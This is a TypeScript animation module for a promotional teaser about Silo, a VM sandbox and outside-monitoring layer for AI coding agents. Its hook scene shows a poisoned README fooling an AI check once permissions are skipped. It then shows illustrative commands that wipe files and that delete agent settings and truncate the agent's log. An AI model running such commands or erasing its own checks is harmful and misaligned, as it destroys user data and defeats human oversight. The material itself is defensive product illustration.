import type { FilmModule, SceneMeta, StageEngineApi, SubtitleCue, TimelineData } from '../types';

const LS = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localStart : 0);

export const TEASER_TIMELINE: TimelineData = {
  title: 'Silo · First sight',
  scenes: [
    {
      index: 0,
      id: 'hook',
      title: 'Prompts off on your laptop',
      start: 0,
      end: 13.0075,
      duration: 13.0075,
      lines: [
        {
          index: 0,
          text: 'Approval prompts slow AI agents to a crawl.',
          start: 0.3,
          end: 3.84,
          localStart: 0.3,
          localEnd: 3.84,
          duration: 3.54,
        },
        {
          index: 1,
          text: 'Turn them off on your laptop, and one tricked command can wipe files, edit its own checks, or leak your secret keys.',
          start: 3.84,
          end: 12.3575,
          localStart: 3.84,
          localEnd: 12.3575,
          duration: 8.5175,
        },
      ],
    },
    {
      index: 1,
      id: 'flip',
      title: 'Control moves outside',
      start: 13.0075,
      end: 25.5852,
      duration: 12.5777,
      lines: [
        {
          index: 0,
          text: 'Silo moves control outside.',
          start: 13.2875,
          end: 16.0175,
          localStart: 0.28,
          localEnd: 3.01,
          duration: 2.73,
        },
        {
          index: 1,
          text: 'Every agent gets its own macOS or Linux virtual machine on your Mac — full admin power inside, zero reach outside.',
          start: 16.0175,
          end: 25.0352,
          localStart: 3.01,
          localEnd: 12.0277,
          duration: 9.0177,
        },
      ],
    },
    {
      index: 2,
      id: 'computers',
      title: 'Real computers at full speed',
      start: 25.5852,
      end: 36.2706,
      duration: 10.6854,
      lines: [
        {
          index: 0,
          text: 'Inside, your agents run Docker, Xcode, and full browser tests on their own screen — without stealing your mouse or touching your Mac.',
          start: 25.8652,
          end: 35.7206,
          localStart: 0.28,
          localEnd: 10.1354,
          duration: 9.8554,
        },
      ],
    },
    {
      index: 3,
      id: 'boundary',
      title: 'Placeholders, rules and holds',
      start: 36.2706,
      end: 52.23,
      duration: 15.9594,
      lines: [
        {
          index: 0,
          text: 'Your real keys never enter the machine — only placeholders, swapped solely for allowed services.',
          start: 36.5506,
          end: 44.4406,
          localStart: 0.28,
          localEnd: 8.17,
          duration: 7.89,
        },
        {
          index: 1,
          text: 'Rogue uploads stop cold, and big moves like deploys hold for your yes on Mac or phone.',
          start: 44.4406,
          end: 51.53,
          localStart: 8.17,
          localEnd: 15.2594,
          duration: 7.0894,
        },
      ],
    },
    {
      index: 4,
      id: 'record',
      title: 'Outside record and receipts',
      start: 52.23,
      end: 67.6562,
      duration: 15.4262,
      lines: [
        {
          index: 0,
          text: 'Everything that crosses disk, network, or models lands in an outside record the agent can\'t edit — catching when it claims tests passed after weakening your config, and handing you a clean receipt.',
          start: 52.51,
          end: 67.0062,
          localStart: 0.28,
          localEnd: 14.7762,
          duration: 14.4962,
        },
      ],
    },
    {
      index: 5,
      id: 'scale',
      title: 'Rewind, parallel forks and extensions',
      start: 67.6562,
      end: 85.951,
      duration: 18.2948,
      lines: [
        {
          index: 0,
          text: 'Silo auto-checkpoints as agents work: rewind a whole computer — files and conversation — in one click, or fork it into parallel runs.',
          start: 67.9362,
          end: 79.6362,
          localStart: 0.28,
          localEnd: 11.98,
          duration: 11.7,
        },
        {
          index: 1,
          text: 'Layer on spend caps and guards that can only protect, never grant.',
          start: 79.6362,
          end: 85.201,
          localStart: 11.98,
          localEnd: 17.5448,
          duration: 5.5648,
        },
      ],
    },
    {
      index: 6,
      id: 'close',
      title: 'Summary',
      start: 85.951,
      end: 89.951,
      duration: 4,
      lines: [],
    },
  ],
  totalDuration: 89.951,
  audioDuration: 90.401,
};

export const TEASER_SUBTITLES: SubtitleCue[] = [
  {
    index: 1,
    start: 0.3,
    end: 3.84,
    text: 'Approval prompts slow AI agents to a crawl.',
  },
  {
    index: 2,
    start: 3.84,
    end: 8.9305,
    text: 'Turn them off on your laptop, and one tricked command can wipe files,',
  },
  {
    index: 3,
    start: 8.9505,
    end: 12.3575,
    text: 'edit its own checks, or leak your secret keys.',
  },
  {
    index: 4,
    start: 13.2875,
    end: 16.0175,
    text: 'Silo moves control outside.',
  },
  {
    index: 5,
    start: 16.0175,
    end: 21.5039,
    text: 'Every agent gets its own macOS or Linux virtual machine on your Mac —',
  },
  {
    index: 6,
    start: 21.5239,
    end: 25.0352,
    text: 'full admin power inside, zero reach outside.',
  },
  {
    index: 7,
    start: 25.8652,
    end: 32.0422,
    text: 'Inside, your agents run Docker, Xcode, and full browser tests on their own screen —',
  },
  {
    index: 8,
    start: 32.0622,
    end: 35.7206,
    text: 'without stealing your mouse or touching your Mac.',
  },
  {
    index: 9,
    start: 36.5506,
    end: 39.8527,
    text: 'Your real keys never enter the machine —',
  },
  {
    index: 10,
    start: 39.8727,
    end: 44.4406,
    text: 'only placeholders, swapped solely for allowed services.',
  },
  {
    index: 11,
    start: 44.4406,
    end: 51.53,
    text: 'Rogue uploads stop cold, and big moves like deploys hold for your yes on Mac or phone.',
  },
  {
    index: 12,
    start: 52.51,
    end: 55.3216,
    text: 'Everything that crosses disk, network,',
  },
  {
    index: 13,
    start: 55.3416,
    end: 59.7381,
    text: 'or models lands in an outside record the agent can\'t edit —',
  },
  {
    index: 14,
    start: 59.7581,
    end: 64.5951,
    text: 'catching when it claims tests passed after weakening your config,',
  },
  {
    index: 15,
    start: 64.6151,
    end: 67.0062,
    text: 'and handing you a clean receipt.',
  },
  {
    index: 16,
    start: 67.9362,
    end: 73.5003,
    text: 'Silo auto-checkpoints as agents work: rewind a whole computer —',
  },
  {
    index: 17,
    start: 73.5203,
    end: 79.6362,
    text: 'files and conversation — in one click, or fork it into parallel runs.',
  },
  {
    index: 18,
    start: 79.6362,
    end: 85.201,
    text: 'Layer on spend caps and guards that can only protect, never grant.',
  },
];

export const teaserFilm: FilmModule = {
  id: 'teaser',
  timeline: TEASER_TIMELINE,
  subtitles: TEASER_SUBTITLES,
  blueprint: false,
  xfade: 0.56,
  previewTime: 22.0,
  idleAnimated: false,
  poster(root: HTMLElement, E: StageEngineApi) {
    root.innerHTML = `
      <div class="st-card-amber" style="position:absolute;left:56px;right:56px;top:38px;height:874px;border-radius:24px;padding:20px 26px 24px 26px;display:flex;flex-direction:column;gap:16px;">
        <div style="display:flex;align-items:center;justify-content:space-between;padding:0 2px;">
          <div style="display:flex;align-items:center;gap:10px;">
            ${E.SILO_MARK(26)}
            <span style="font-size:22px;font-weight:600;letter-spacing:-0.02em;color:var(--st-ink);">Silo</span>
          </div>
          <span class="st-mono" style="font-size:19px;color:var(--st-muted);">Apple Silicon · macOS &amp; Linux VMs</span>
        </div>

        <div style="flex:1;min-height:0;display:grid;grid-template-columns:562px 96px 1fr;align-items:stretch;">
          <!-- LEFT: Isolated computers inside Silo -->
          <div style="border:2px dashed var(--st-line-hi);border-radius:18px;background:var(--st-svg-surface);padding:20px 22px;display:flex;flex-direction:column;gap:14px;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span class="st-mono" style="font-size:19px;font-weight:500;letter-spacing:0.06em;color:var(--st-muted);">AGENT COMPUTERS</span>
              <span class="st-mono" style="font-size:19px;color:var(--st-ok);">full access inside</span>
            </div>

            <div class="st-card" style="flex:1.16;padding:16px 18px;display:flex;flex-direction:column;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('monitor', 22, 'var(--st-info)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">macOS</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">own screen · Xcode</span>
              </div>
              <div class="st-well" style="flex:1;position:relative;overflow:hidden;background:var(--st-svg-desktop-bg);padding:12px;display:grid;grid-template-columns:1.55fr 0.85fr;gap:12px;">
                <div style="border-radius:10px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;display:flex;flex-direction:column;">
                  <div style="height:32px;padding:0 12px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:8px;">
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);margin-left:4px;">localhost:3000</span>
                  </div>
                  <div style="padding:12px 14px;display:flex;flex-direction:column;gap:9px;flex:1;justify-content:center;">
                    <div style="height:10px;width:78%;border-radius:5px;background:var(--st-svg-bar-track);"></div>
                    <div style="height:10px;width:54%;border-radius:5px;background:var(--st-svg-bar-track);opacity:0.7;"></div>
                    <div style="margin-top:4px;display:inline-flex;align-self:flex-start;padding:6px 14px;border-radius:8px;background:var(--st-ok-wash-strong);border:1.4px solid var(--st-ok-border);font-family:var(--mono);font-size:19px;color:var(--st-ok);">✓ E2E pass</div>
                  </div>
                </div>
                <div style="border-radius:16px;background:var(--st-surface);border:1.8px solid var(--st-line-hi);padding:10px;display:flex;flex-direction:column;justify-content:space-between;align-items:center;">
                  <span style="width:34px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                  <div style="width:100%;flex:1;margin:8px 0;border-radius:10px;background:var(--st-svg-info);border:1px solid var(--st-info-border);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:6px;padding:6px;">
                    <span class="st-mono" style="font-size:19px;font-weight:500;color:var(--st-info);">iOS</span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-ok);">✓ pass</span>
                  </div>
                  <span style="width:42px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                </div>
                <svg width="26" height="26" viewBox="0 0 24 24" style="position:absolute;left:206px;top:132px;pointer-events:none;filter:var(--st-cursor-shadow);" aria-hidden="true">
                  <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-accent)" stroke="var(--st-cursor-stroke)" stroke-width="1.5"/>
                </svg>
              </div>
            </div>

            <div class="st-card" style="flex:0.94;padding:16px 18px;display:flex;flex-direction:column;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('terminal', 22, 'var(--st-ok)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">Linux</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">CLI · Docker</span>
              </div>
              <div class="st-well" style="flex:1;padding:14px 16px;font-family:var(--mono);font-size:19px;line-height:1.68;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:center;">
                <div><span style="color:var(--st-ok);">$</span> npm test &amp;&amp; docker compose up</div>
                <div style="color:var(--st-ok);">✓ 148 passed · :3000</div>
                <div style="margin-top:4px;"><span style="color:var(--st-ok);">$</span> git push origin fix/auth</div>
              </div>
            </div>

            <div style="display:flex;align-items:center;justify-content:space-between;gap:10px;">
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Claude Code</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Codex</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">SSH · Git</span>
            </div>
          </div>

          <!-- CENTER: Outside boundary spine -->
          <div style="position:relative;display:flex;align-items:stretch;justify-content:center;">
            <svg width="96" height="778" viewBox="0 0 96 778" style="width:96px;height:100%;overflow:visible;" aria-hidden="true">
              <line x1="48" y1="6" x2="48" y2="772" stroke="var(--st-accent)" stroke-width="3.4" stroke-linecap="round"/>
              <line x1="0" y1="210" x2="88" y2="210" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,201 90,210 78,219" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,201 57,210 48,219 39,210" fill="var(--st-accent)"/>
              <rect x="16" y="164" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="186" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">net</text>

              <rect x="6" y="314" width="84" height="44" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2"/>
              <text x="48" y="343" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">EDGE</text>

              <line x1="0" y1="464" x2="88" y2="464" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,455 90,464 78,473" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,455 57,464 48,473 39,464" fill="var(--st-accent)"/>
              <rect x="16" y="418" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="440" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">disk</text>
            </svg>
          </div>

          <!-- RIGHT: Enforced outside the computer -->
          <div style="display:flex;flex-direction:column;">
            <div class="st-card" style="height:576px;border-color:var(--st-accent-border);padding:20px 24px;display:flex;flex-direction:column;gap:14px;">
              <div style="display:flex;align-items:center;">
                <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-accent-hi);">OUTSIDE · ENFORCED BY SILO</span>
              </div>

              <div style="flex:1;display:grid;grid-template-columns:1fr 1fr;grid-template-rows:1fr 1fr;gap:14px;">
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('filetext', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Outside record</span>
                  </div>
                  <div style="flex:1;display:flex;flex-direction:column;justify-content:space-between;gap:7px;">
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">POST api.anthropic.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">edit src/auth.ts</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;border-style:dashed;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-info);">"All 148 tests passed"</span>
                      <span class="st-pill st-pill-info" style="font-size:19px;padding:4px 10px;">REPORT</span>
                    </div>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('shield', 21, 'var(--st-ok)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Exact rules</span>
                  </div>
                  <div style="flex:1;display:flex;flex-direction:column;justify-content:space-between;gap:7px;">
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">api.github.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">ALLOW</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">pastebin.com</span>
                      <span class="st-pill st-pill-bad" style="font-size:19px;padding:4px 10px;">DENY</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">deploy prod</span>
                      <span class="st-pill st-pill-amber" style="font-size:19px;padding:4px 10px;">HOLD</span>
                    </div>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('key', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Real keys stay outside</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <rect x="4" y="16" width="152" height="52" rx="10" fill="var(--st-svg-well)" stroke="var(--st-wire)" stroke-width="1.6" stroke-dasharray="6 4"/>
                      <text x="80" y="49" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">silo_ref_•••</text>
                      <text x="80" y="98" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">placeholder</text>

                      <line x1="156" y1="42" x2="188" y2="42" stroke="var(--st-wire)" stroke-width="2"/>
                      <rect x="188" y="18" width="80" height="48" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="228" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">swap</text>
                      <line x1="268" y1="42" x2="300" y2="42" stroke="var(--st-accent)" stroke-width="2.4"/>

                      <rect x="300" y="16" width="152" height="52" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="376" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">real token</text>
                      <text x="376" y="98" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">api.github.com</text>
                    </svg>
                  </div>
                </div>

                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('rotate', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Rewind &amp; forks</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <line x1="56" y1="40" x2="380" y2="40" stroke="var(--st-line-hi)" stroke-width="2.6"/>
                      <circle cx="56" cy="40" r="8" fill="var(--st-ink)"/>
                      <text x="56" y="21" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ck-01</text>

                      <circle cx="192" cy="40" r="10" fill="var(--st-accent)"/>
                      <text x="192" y="21" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">clean</text>

                      <circle cx="380" cy="40" r="8" fill="var(--st-bad)"/>
                      <text x="380" y="21" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">broken</text>

                      <path d="M368 56 C326 80 252 80 208 56" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round"/>
                      <polyline points="218,52 206,55 211,66" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
                      <text x="292" y="96" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">rewind</text>

                      <path d="M192 50 C192 84 172 95 134 95 L108 95" fill="none" stroke="var(--st-violet)" stroke-width="2.4" stroke-linecap="round"/>
                      <rect x="20" y="74" width="90" height="38" rx="9" fill="var(--st-svg-violet)" stroke="var(--st-violet)" stroke-width="1.6"/>
                      <text x="65" y="100" text-anchor="middle" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="19" font-weight="500">fork</text>
                    </svg>
                  </div>
                </div>
              </div>
            </div>

            <div style="height:38px;display:flex;align-items:center;justify-content:center;">
              <svg width="1080" height="38" viewBox="0 0 1080 38" style="width:100%;height:38px;" aria-hidden="true">
                <line x1="160" y1="0" x2="160" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="415" y1="0" x2="415" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="665" y1="0" x2="665" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="920" y1="0" x2="920" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <polygon points="160,13 166,19 160,25 154,19" fill="var(--st-accent)"/>
                <polygon points="415,13 421,19 415,25 409,19" fill="var(--st-accent)"/>
                <polygon points="665,13 671,19 665,25 659,19" fill="var(--st-accent)"/>
                <polygon points="920,13 926,19 920,25 914,19" fill="var(--st-accent)"/>
              </svg>
            </div>

            <div class="st-card" style="height:164px;padding:20px 24px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:10px;">
                ${E.svgIcon('layers', 20, 'var(--st-violet)')}
                <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-ink);">ISOLATED EXTENSIONS (PRECAUTIONS ONLY)</span>
              </div>

              <div style="display:grid;grid-template-columns:1.06fr 0.98fr 1.18fr 0.98fr 0.80fr;gap:12px;">
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-violet);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Said vs. Done</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-ok);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Spend caps</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-info);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Package-age gate</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-accent);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Deploy hold</span>
                </div>
                <div style="border-radius:10px;border:1.8px dashed var(--st-accent-border);background:var(--st-accent-wash);padding:16px 10px;display:flex;align-items:center;justify-content:center;text-align:center;">
                  <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);white-space:nowrap;">+ Your own</span>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>
    `;
  },

  scenes: {
    // Scene 0: THE TRAP — Beat A (Prompt fatigue modals) -> Beat B (Prompts off: wipe files, edit checks, leak keys)
    hook(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <!-- BEAT A: Approval prompt overload slamming across the screen -->
        <div id="h-beat-a" style="position:absolute;inset:0;">
          <div style="position:absolute;top:58px;left:110px;right:110px;text-align:center;">
            <span class="st-pill st-pill-muted" style="margin-bottom:14px;">Today · running agents on your laptop</span>
            <h2 class="st-serif" style="font-size:62px;">Approval prompts <span class="st-serif-gold">slow agents to a crawl.</span></h2>
          </div>

          <!-- Background agent terminal blocked waiting -->
          <div class="st-card" style="position:absolute;left:220px;right:220px;top:248px;height:560px;padding:28px 34px;opacity:0.75;display:flex;flex-direction:column;gap:18px;">
            <div style="display:flex;align-items:center;justify-content:space-between;padding-bottom:14px;border-bottom:1px solid var(--st-line);">
              <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-muted);">AGENT TERMINAL · WAITING ON YOU</span>
              <span class="st-pill st-pill-amber">PAUSED · 14 PROMPTS</span>
            </div>
            <div class="st-mono" style="font-size:21px;line-height:1.9;color:var(--st-muted);">
              <div>$ npm install sqlite3 &nbsp;→ waiting for approval...</div>
              <div>$ edit src/auth.ts &nbsp;→ waiting for approval...</div>
              <div>$ docker compose up &nbsp;→ waiting for approval...</div>
              <div>$ curl api.github.com &nbsp;→ waiting for approval...</div>
            </div>
          </div>

          <!-- Four kinetic modal prompts stacking in smoothly -->
          <div id="h-m1" class="st-card-amber" style="position:absolute;left:320px;top:310px;width:620px;padding:22px 26px;background:linear-gradient(var(--st-accent-wash),var(--st-accent-wash)),var(--st-surface);box-shadow:var(--st-shadow);display:flex;align-items:center;justify-content:space-between;gap:18px;opacity:0;will-change:transform,opacity;">
            <div>
              <div class="st-mono" style="font-size:19px;color:var(--st-accent-hi);">ALLOW COMMAND?</div>
              <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);margin-top:4px;">npm install sqlite3</div>
            </div>
            <div style="display:flex;gap:10px;"><span class="st-pill st-pill-muted">Deny</span><span class="st-pill st-pill-ok">Allow</span></div>
          </div>

          <div id="h-m2" class="st-card-amber" style="position:absolute;left:510px;top:406px;width:620px;padding:22px 26px;background:linear-gradient(var(--st-accent-wash),var(--st-accent-wash)),var(--st-surface);box-shadow:var(--st-shadow);display:flex;align-items:center;justify-content:space-between;gap:18px;opacity:0;will-change:transform,opacity;">
            <div>
              <div class="st-mono" style="font-size:19px;color:var(--st-accent-hi);">ALLOW FILE WRITE?</div>
              <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);margin-top:4px;">edit src/auth.ts</div>
            </div>
            <div style="display:flex;gap:10px;"><span class="st-pill st-pill-muted">Deny</span><span class="st-pill st-pill-ok">Allow</span></div>
          </div>

          <div id="h-m3" class="st-card-amber" style="position:absolute;left:710px;top:502px;width:620px;padding:22px 26px;background:linear-gradient(var(--st-accent-wash),var(--st-accent-wash)),var(--st-surface);box-shadow:var(--st-shadow);display:flex;align-items:center;justify-content:space-between;gap:18px;opacity:0;will-change:transform,opacity;">
            <div>
              <div class="st-mono" style="font-size:19px;color:var(--st-accent-hi);">ALLOW DOCKER?</div>
              <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);margin-top:4px;">docker compose up -d</div>
            </div>
            <div style="display:flex;gap:10px;"><span class="st-pill st-pill-muted">Deny</span><span class="st-pill st-pill-ok">Allow</span></div>
          </div>

          <div id="h-m4" class="st-card-bad" style="position:absolute;left:900px;top:598px;width:640px;padding:22px 26px;background:linear-gradient(var(--st-bad-wash),var(--st-bad-wash)),var(--st-surface);box-shadow:var(--st-shadow);display:flex;align-items:center;justify-content:space-between;gap:18px;opacity:0;will-change:transform,opacity;">
            <div>
              <div class="st-mono" style="font-size:19px;color:var(--st-bad);">PROMPTS TURNED OFF</div>
              <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);margin-top:4px;">--dangerously-skip-permissions</div>
            </div>
            <span class="st-pill st-pill-bad">OFF</span>
          </div>
        </div>

        <!-- BEAT B: Prompts off on your laptop — 3 rapid failures (wipe, edit checks, leak keys) -->
        <div id="h-beat-b" style="position:absolute;inset:0;visibility:hidden;opacity:0;">
          <div style="position:absolute;top:50px;left:96px;right:96px;text-align:center;">
            <h2 class="st-serif" style="font-size:58px;">Prompts off on your laptop: <span style="color:var(--st-bad);">one tricked command hits everything.</span></h2>
          </div>

          <div id="h-laptop" class="st-card" style="position:absolute;left:96px;top:162px;width:1304px;height:716px;padding:26px 32px;border-color:var(--st-bad-border);overflow:hidden;display:flex;flex-direction:column;gap:20px;">
            <div id="h-breach-glow" style="position:absolute;inset:0;pointer-events:none;background:radial-gradient(ellipse 840px 480px at 80% 62%, var(--st-breach-glow), transparent 72%);opacity:0;"></div>

            <div style="display:flex;align-items:center;justify-content:space-between;padding-bottom:16px;border-bottom:1px solid var(--st-line);position:relative;z-index:2;">
              <div style="display:flex;align-items:center;gap:14px;">
                ${E.svgIcon('terminal', 23, 'var(--st-bad)')}
                <span class="st-mono" style="font-size:20px;font-weight:600;letter-spacing:0.05em;">YOUR LAPTOP · PROMPTS OFF</span>
              </div>
              <div style="display:flex;gap:10px;">
                <span class="st-pill st-pill-muted">Your files</span>
                <span class="st-pill st-pill-muted">Local rules</span>
                <span class="st-pill st-pill-bad">Real keys (.env)</span>
              </div>
            </div>

            <div class="st-well" style="padding:14px 20px;font-family:var(--mono);font-size:20px;color:var(--st-muted);display:flex;justify-content:space-between;position:relative;z-index:2;">
              <span># agent reads poisoned README.md in repo...</span>
              <span class="st-pill st-pill-violet" id="h-ai-pill">AI CHECK · FOOLED → ALLOWED</span>
            </div>

            <!-- 3 cascading real failures stacked cleanly one after the other -->
            <div style="display:flex;flex-direction:column;justify-content:flex-start;gap:18px;position:relative;z-index:2;">
              <div id="h-f1" class="st-card" style="padding:20px 24px;border-color:var(--st-bad-border);display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div style="display:flex;align-items:center;gap:16px;">
                  ${E.svgIcon('trash', 24, 'var(--st-bad)')}
                  <div>
                    <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);"><span style="color:var(--st-bad);">$</span> rm -rf ~/Documents/q4-plan</div>
                    <div style="font-size:19px;color:var(--st-muted);margin-top:3px;">Wipes personal or company files on your laptop</div>
                  </div>
                </div>
                <span class="st-pill st-pill-bad">FILES WIPED</span>
              </div>

              <div id="h-f2" class="st-card" style="padding:20px 24px;border-color:var(--st-bad-border);display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div style="display:flex;align-items:center;gap:16px;">
                  ${E.svgIcon('eye', 24, 'var(--st-bad)')}
                  <div>
                    <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);"><span style="color:var(--st-bad);">$</span> rm .claude/settings.json &amp;&amp; truncate -s 0 agent.log</div>
                    <div style="font-size:19px;color:var(--st-muted);margin-top:3px;">Switches off local checks &amp; erases its own log</div>
                  </div>
                </div>
                <span class="st-pill st-pill-bad">CHECKS EDITED</span>
              </div>

